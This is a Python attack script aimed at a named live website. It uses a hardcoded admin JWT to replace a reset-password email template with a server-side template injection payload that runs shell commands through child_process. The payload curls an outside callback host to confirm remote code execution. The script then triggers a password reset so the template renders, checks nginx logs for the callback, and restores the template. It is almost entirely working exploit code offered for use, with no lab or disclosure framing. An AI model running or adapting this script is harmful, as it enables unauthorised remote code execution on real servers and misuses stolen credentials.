import json, urllib.request, urllib.error, time, subprocess, random, string
BASE='https://nkbangladesh.co.bd'
JWT='eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJpZCI6MiwiaWF0IjoxNzk2MTgyMzQ1LCJleHAiOjE3OTg3NzQzNDV9.4odKyiHZhRTEeYRRG3EtF3CYDq2O0HBPPlT0VGM0QS8'
UA='Mozilla/5.0'
def req(path, method='GET', body=None, timeout=30, auth=True):
    h={'User-Agent':UA}
    if auth: h['Authorization']='Bearer '+JWT
    data=None
    if body is not None:
        data=json.dumps(body).encode(); h['Content-Type']='application/json'
    r=urllib.request.Request(BASE+path,data=data,method=method,headers=h)
    try:
        resp=urllib.request.urlopen(r,timeout=timeout)
        return resp.status, resp.read().decode('utf-8','replace')
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode('utf-8','replace')
    except Exception as e:
        return -1, repr(e)

st,b=req('/users-permissions/email-templates'); tpl=json.loads(b)
print('GET',st,list(tpl.keys()))
rand=''.join(random.choice(string.ascii_lowercase+string.digits) for _ in range(6))
email='i14647b'+rand+'@example.com'; pw='Str0ng!14647'
st,b=req('/api/auth/local/register','POST',{'username':'i14647b'+rand,'email':email,'password':pw},auth=False)
print('REGISTER',st,b[:180])

PAY="<%try{process.getBuiltinModule('child_process').execSync(\"curl -s -m 8 'https://attendance.ava.co.bd/media-bucket/attendance/objssti14647a'\")}catch(e){try{process.mainModule.require('child_process').execSync(\"curl -s -m 8 'https://attendance.ava.co.bd/media-bucket/attendance/objssti14647b'\")}catch(x){}}%>"
m=json.loads(json.dumps(tpl))
m['reset_password']['options']['object']=PAY
st,b=req('/users-permissions/email-templates','PUT',{'email-templates':m})
print('PUT_OBJ',st,b[:140])
st,b=req('/users-permissions/email-templates'); rb=json.loads(b)
print('STORED_OBJ', repr(rb['reset_password']['options']['object'][:80]))

st,b=req('/api/auth/forgot-password','POST',{'email':email},auth=False)
print('FORGOT',st,b[:200].replace('\n',' '))
time.sleep(5)
out=subprocess.run("grep -a objssti14647 /var/log/nginx/access.log | tail -5",shell=True,capture_output=True,text=True,timeout=20)
print('CALLBACK_HITS:', out.stdout.strip() if out.stdout.strip() else 'NONE')
err=subprocess.run("tail -20 /var/log/nginx/error.log",shell=True,capture_output=True,text=True,timeout=20)
print('AVA_ERRLOG_TAIL:', err.stdout.strip()[-400:])

st,b=req('/users-permissions/email-templates','PUT',{'email-templates':tpl})
print('RESTORE',st,b[:80])
print('T3_DONE')
